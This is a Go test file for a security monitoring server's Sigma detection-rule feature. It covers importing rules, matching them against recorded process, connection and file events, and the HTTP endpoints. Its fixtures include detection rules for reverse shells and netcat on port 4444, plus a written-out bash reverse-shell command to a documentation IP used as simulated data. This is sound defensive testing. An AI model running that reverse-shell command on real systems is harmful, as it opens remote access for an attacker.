package server

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"testing"

	"boitenoire/internal/proto"
)

const (
	shellRule = `title: Shell lancé par un serveur web
id: AAAA
logsource: {product: linux, category: process_creation}
detection:
    s:
        ParentImage|endswith: /nginx
        CommandLine|contains: 'sh -i >& /dev/tcp'
    condition: s
level: high
`
	portRule = `title: Port 4444
logsource: {product: linux, category: network_connection}
detection:
    s: {DestinationPort: 4444, Initiated: 'true', Image|endswith: /nc}
    condition: s
`
	logRule     = "title: Journal\nid: eeee\nlogsource: {product: linux, service: sshd}\ndetection: {s: [Failed], condition: s}\n"
	fileRule    = "title: Fichier\nid: ffff\nlogsource: {product: linux, category: file_event}\ndetection: {s: {TargetFilename|startswith: /etc/cron.d/, Image|endswith: /bash}, condition: s}\n"
	windowsRule = "title: Windows\nlogsource: {product: windows}\ndetection: {s: {Image: x}, condition: s}\n"
)

func importAll(t *testing.T, s *Store, src ...string) *ImportReport {
	t.Helper()
	var f []ruleFile
	for _, x := range src {
		f = append(f, ruleFile{"r.yml", []byte(x)})
	}
	rep := &ImportReport{}
	if err := s.ImportSigma(f, rep); err != nil {
		t.Fatal(err)
	}
	return rep
}

func ruleIDs(t *testing.T, s *Store) (ids []int64) {
	t.Helper()
	l, err := s.SigmaRules(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	for _, r := range l {
		ids = append(ids, r.ID)
	}
	return ids
}

func TestSigmaImportTwice(t *testing.T) {
	s, _ := newStore(t)
	if r := importAll(t, s, shellRule, portRule, logRule, windowsRule, "title: x"); r.Added != 3 || r.Unusable != 1 || r.Other != 1 || r.Failed != 1 {
		t.Errorf("%+v", r)
	}
	ids := ruleIDs(t, s)
	if r := importAll(t, s, shellRule, portRule+"level: low\n"); r.Unchanged != 1 || r.Updated != 1 || r.Added != 0 {
		t.Errorf("%+v", r)
	}
	if l, _ := s.SigmaRules(context.Background()); len(l) != 3 || l[1].Level != "low" {
		t.Errorf("%+v", l)
	}
	if err := s.DeleteSigma(ids[:2]); err != nil || len(ruleIDs(t, s)) != 1 {
		t.Errorf("suppression : %v", err)
	}
}

func TestSigmaRun(t *testing.T) {
	s, _ := newStore(t, "a", "b")
	importAll(t, s, shellRule, portRule, fileRule)
	b := batch("1", "m")
	b.SentAt = t0 + 7200000
	bad := `bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'`
	b.Procs = []proto.Proc{
		{ID: 1, PID: 1, Exe: "/usr/sbin/nginx", Cmd: "nginx", Start: t0 - 9e6, Exec: true},
		{ID: 2, PID: 2, Parent: 1, Exe: "/bin/bash", Cmd: bad, Start: t0, End: t0 + 10, Exec: true},
		{ID: 3, PID: 3, Parent: 1, Exe: "/bin/bash", Cmd: bad, Start: t0, End: t0 + 10},                    // simple fork
		{ID: 4, PID: 4, Parent: 9, Exe: "/bin/bash", Cmd: bad, Start: t0, End: t0 + 10, Exec: true},        // autre parent, inconnu
		{ID: 5, PID: 5, Parent: 1, Exe: "/bin/bash", Cmd: bad, Start: t0 + 3e6, End: t0 + 4e6, Exec: true}, // hors période
		{ID: 6, PID: 6, Parent: 2, Exe: "/usr/bin/nc", Cmd: "nc x 4444", Start: t0 - 5000, Exec: true},     // toujours là
	}
	b.Conns = []proto.Conn{
		{ID: 1, Proto: "tcp", RAddr: "203.0.113.9", RPort: 4444, Proc: 6, Start: t0 - 4000},
		{ID: 2, Proto: "tcp", RAddr: "203.0.113.9", RPort: 4444, Proc: 1, Start: t0},
		{ID: 3, Proto: "tcp", RAddr: "203.0.113.9", RPort: 50000, LPort: 4444, In: true, Proc: 6, Start: t0},
	}
	b.Files = []proto.File{
		{ID: 1, Proc: 2, Op: "create", Path: "/etc/cron.d/x", Start: t0, End: t0, Count: 1},
		{ID: 2, Proc: 2, Op: "delete", Path: "/etc/cron.d/x", Start: t0, End: t0, Count: 1},
		{ID: 3, Proc: 6, Op: "create", Path: "/etc/cron.d/x", Start: t0, End: t0, Count: 1},
		{ID: 4, Proc: 2, Op: "create", Path: "/etc/cron.d/x", Start: t0 - 5000, End: t0 - 4000, Count: 1}, // hors période
	}
	ingest(t, s, 1, b)
	other := batch("2", "n")
	other.Procs = b.Procs[:2]
	ingest(t, s, 2, other)

	run, err := s.RunSigma(context.Background(), 1, t0, t0+60000, ruleIDs(t, s))
	if err != nil {
		t.Fatal(err)
	}
	if run.Rules != 3 || run.Procs != 4 || run.Conns != 3 || run.Files != 3 || len(run.Hits) != 3 {
		t.Fatalf("%+v", run)
	}
	for _, h := range run.Hits {
		if h.Total != 1 || !(len(h.Procs) == 1 && h.Procs[0].ID == 2 && h.Procs[0].Host == 1 || len(h.Conns) == 1 && h.Conns[0].ID == 1 || len(h.Files) == 1 && h.Files[0].ID == 1) {
			t.Errorf("%+v", h)
		}
	}
}

func TestSigmaHTTP(t *testing.T) {
	s, _ := newStore(t, "a")
	if err := s.SetPassword("un mot de passe"); err != nil {
		t.Fatal(err)
	}
	h := (&Server{Store: s}).Handler()
	cookie := "x"
	do := func(method, path, ctype string, body []byte) *httptest.ResponseRecorder {
		r := httptest.NewRequest(method, path, bytes.NewReader(body))
		r.Header.Set("Content-Type", ctype)
		r.AddCookie(&http.Cookie{Name: cookieName, Value: cookie})
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		return w
	}
	for _, p := range [][2]string{{"GET", "rules"}, {"GET", "source"}, {"POST", "import"}, {"POST", "delete"}, {"POST", "run"}} {
		if w := do(p[0], "/api/sigma/"+p[1], "", nil); w.Code != 401 {
			t.Errorf("%s sans session : %d", p[1], w.Code)
		}
	}
	cookie = do("POST", "/api/login", "", []byte(`{"password":"un mot de passe"}`)).Result().Cookies()[0].Value

	var z, form bytes.Buffer
	zw := zip.NewWriter(&z)
	for n, src := range map[string]string{"rules/a.yml": shellRule, "rules/b.yaml": windowsRule, "LISEZMOI.txt": "rien", "rules/c.yml": "a: ["} {
		w, _ := zw.Create(n)
		w.Write([]byte(src))
	}
	zw.Close()
	mw := multipart.NewWriter(&form)
	for n, src := range map[string][]byte{"regles.zip": z.Bytes(), "p.yml": []byte("\ufeff" + portRule)} {
		w, _ := mw.CreateFormFile("file", n)
		w.Write(src)
	}
	mw.Close()
	w := do("POST", "/api/sigma/import", mw.FormDataContentType(), form.Bytes())
	var rep ImportReport
	json.Unmarshal(w.Body.Bytes(), &rep)
	if w.Code != 200 || rep.Added != 2 || rep.Other != 1 || rep.Failed != 1 || rep.Errors[0].File != "rules/c.yml" {
		t.Errorf("import : %d %s", w.Code, w.Body)
	}
	if w := do("POST", "/api/sigma/import", mw.FormDataContentType(), []byte("--"+mw.Boundary()+"--\r\n")); w.Code != 400 {
		t.Errorf("import vide : %d", w.Code)
	}
	if w := do("POST", "/api/sigma/run", "", []byte(`{"host":1,"from":1,"to":2,"ids":[1,2]}`)); w.Code != 200 {
		t.Errorf("exécution : %d %s", w.Code, w.Body)
	}
	if w := do("POST", "/api/sigma/run", "", []byte(`{"host":1,"from":2,"to":1,"ids":[1]}`)); w.Code != 400 {
		t.Errorf("période à l'envers : %d", w.Code)
	}
	if w := do("GET", "/api/sigma/source?id=99", "", nil); w.Code != 404 {
		t.Errorf("règle inconnue : %d", w.Code)
	}
}
